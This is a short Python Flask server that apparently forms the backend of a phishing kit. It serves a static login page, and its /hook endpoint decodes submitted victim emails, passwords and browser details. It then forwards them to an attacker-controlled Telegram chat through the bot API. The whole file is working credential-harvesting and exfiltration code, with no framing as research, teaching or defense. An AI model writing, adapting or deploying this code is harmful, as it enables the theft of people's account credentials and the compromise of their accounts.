from flask import Flask, request, jsonify, send_from_directory
from flask_cors import CORS
import requests, os, base64, json

app = Flask(__name__, static_folder="static")
CORS(app)

TELEGRAM_TOKEN = os.environ.get("TG_TOKEN")
CHAT_ID = os.environ.get("TG_CHAT")

@app.route("/", methods=["GET"])
def index():
    return send_from_directory("static", "index.html")

@app.route("/hook", methods=["POST"])
def hook():
    try:
        data = request.get_json()
        decoded = json.loads(base64.b64decode(data.get("data")).decode())
        text = f"""
📩 New Submission:
Email: {decoded['email']}
Password: {decoded['password']}
User Agent: {decoded['ua']}
Language: {decoded['lang']}
Screen: {decoded['screen']}
Page: {decoded['location']}
"""
        requests.post(f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendMessage", json={
            "chat_id": CHAT_ID,
            "text": text
        })
        return jsonify({"status": "success"})
    except Exception as e:
        return jsonify({"error": str(e)}), 400
